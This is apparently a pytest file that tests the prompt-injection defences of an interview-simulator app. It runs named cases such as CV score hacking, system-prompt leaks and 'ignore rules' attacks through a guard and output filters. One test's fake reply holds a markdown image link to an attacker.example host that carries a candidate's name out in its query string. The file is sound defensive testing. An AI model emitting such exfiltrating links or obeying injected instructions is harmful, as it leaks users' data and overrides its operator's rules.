from collections.abc import Iterator
from typing import cast

import pytest
from openai import OpenAI, OpenAIError

from interview_sim.domain.interview import InterviewerTurn, TurnKind
from interview_sim.llm.client import Reply
from interview_sim.security import attack_log
from interview_sim.security.attack_log import run_all_attacks, run_attack
from interview_sim.security.attacks import ATTACKS, AttackCase, GuardCategory
from interview_sim.security.guard import GuardVerdict
from interview_sim.security.output import IMAGE_REMOVED, WITHHELD

CANARY = "CANARY-fake-for-tests"
FAKE_CLIENT = cast(OpenAI, object())


def _case_by_id(case_id: str) -> AttackCase:
    return next(case for case in ATTACKS if case.id == case_id)


class _FakeStream:
    def __init__(self, text: str) -> None:
        self.reply = Reply(text, "stop", 10, 10, 0.0)

    def __iter__(self) -> Iterator[str]:
        mid = len(self.reply.text) // 2
        yield self.reply.text[:mid]
        yield self.reply.text[mid:]


def _patch_calls(
    monkeypatch: pytest.MonkeyPatch,
    *,
    guard_category: GuardCategory = "ok",
    guard_reason: str = "Looks fine.",
    guard_error: Exception | None = None,
    stream_text: str = "Strong fit on React and TypeScript.",
    turn_text: str = "Good point. How did you test it?",
    main_error: Exception | None = None,
) -> list[str]:
    called: list[str] = []

    def fake_check_input(_client: object, _text: str) -> GuardVerdict:
        called.append("guard")
        if guard_error is not None:
            raise guard_error
        return GuardVerdict(category=guard_category, reason=guard_reason)

    def fake_stream_messages(*_args: object, **_kwargs: object) -> _FakeStream:
        called.append("stream")
        if main_error is not None:
            raise main_error
        return _FakeStream(stream_text)

    def fake_send_structured(*_args: object, **_kwargs: object) -> InterviewerTurn:
        called.append("structured")
        if main_error is not None:
            raise main_error
        return InterviewerTurn(message=turn_text, kind=TurnKind.FOLLOW_UP)

    monkeypatch.setattr(attack_log, "check_input", fake_check_input)
    monkeypatch.setattr(attack_log, "stream_messages", fake_stream_messages)
    monkeypatch.setattr(attack_log, "send_structured", fake_send_structured)
    return called


def test_blocked_attack_passes_without_calling_main_model(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    called = _patch_calls(
        monkeypatch, guard_category="prompt_injection", guard_reason="Hidden instruction."
    )
    result = run_attack(FAKE_CLIENT, _case_by_id("indirect-cv-score-hack"), canary=CANARY)

    assert called == ["guard"]
    assert result.main_model_called is False
    assert result.actual_guard == "prompt_injection"
    assert result.output_check == "none"
    assert result.reply_preview == ""
    assert result.passed is True


def test_benign_document_and_chat_controls_pass(monkeypatch: pytest.MonkeyPatch) -> None:
    called = _patch_calls(monkeypatch, guard_category="ok")
    doc_result = run_attack(FAKE_CLIENT, _case_by_id("benign-security-cv"), canary=CANARY)
    chat_result = run_attack(FAKE_CLIENT, _case_by_id("benign-security-answer"), canary=CANARY)

    assert called == ["guard", "stream", "guard", "structured"]
    assert doc_result.main_model_called is True
    assert doc_result.passed is True
    assert "Strong fit" in doc_result.reply_preview
    assert chat_result.main_model_called is True
    assert chat_result.passed is True
    assert "How did you test it?" in chat_result.reply_preview


def test_false_positive_on_benign_case_fails(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_calls(monkeypatch, guard_category="prompt_injection", guard_reason="Saw injection word.")
    result = run_attack(FAKE_CLIENT, _case_by_id("benign-security-cv"), canary=CANARY)

    assert result.main_model_called is False
    assert result.passed is False


def test_slipped_attack_records_layer3_image_neutralisation(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _patch_calls(
        monkeypatch,
        guard_category="ok",
        stream_text="Summary ![](https://attacker.example/?d=Mara) end",
    )
    result = run_attack(FAKE_CLIENT, _case_by_id("indirect-jd-image-exfil"), canary=CANARY)

    assert result.main_model_called is True
    assert result.output_check == "markdown_image"
    assert IMAGE_REMOVED in result.reply_preview
    assert "attacker.example" not in result.reply_preview
    assert result.passed is False


def test_slipped_attack_records_layer3_canary_leak_without_exposing_canary(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _patch_calls(monkeypatch, guard_category="ok", turn_text=f"My rules say: {CANARY}")
    result = run_attack(FAKE_CLIENT, _case_by_id("direct-prompt-leak"), canary=CANARY)

    assert result.main_model_called is True
    assert result.output_check == "canary_leak"
    assert result.reply_preview == WITHHELD
    assert CANARY not in result.reply_preview
    assert result.passed is False


def test_guard_error_fails_closed_without_calling_main_model(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    called = _patch_calls(monkeypatch, guard_error=OpenAIError("timeout"))
    result = run_attack(FAKE_CLIENT, _case_by_id("direct-ignore-rules"), canary=CANARY)

    assert called == ["guard"]
    assert result.actual_guard == "error"
    assert result.guard_reason == "OpenAIError"
    assert result.main_model_called is False
    assert result.passed is False


def test_run_all_attacks_preserves_order(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_calls(monkeypatch, guard_category="off_topic")
    subset = (_case_by_id("off-topic-chat"), _case_by_id("off-topic-documents"))
    results = run_all_attacks(FAKE_CLIENT, subset, canary=CANARY)

    assert [r.id for r in results] == ["off-topic-chat", "off-topic-documents"]
    assert all(r.passed for r in results)
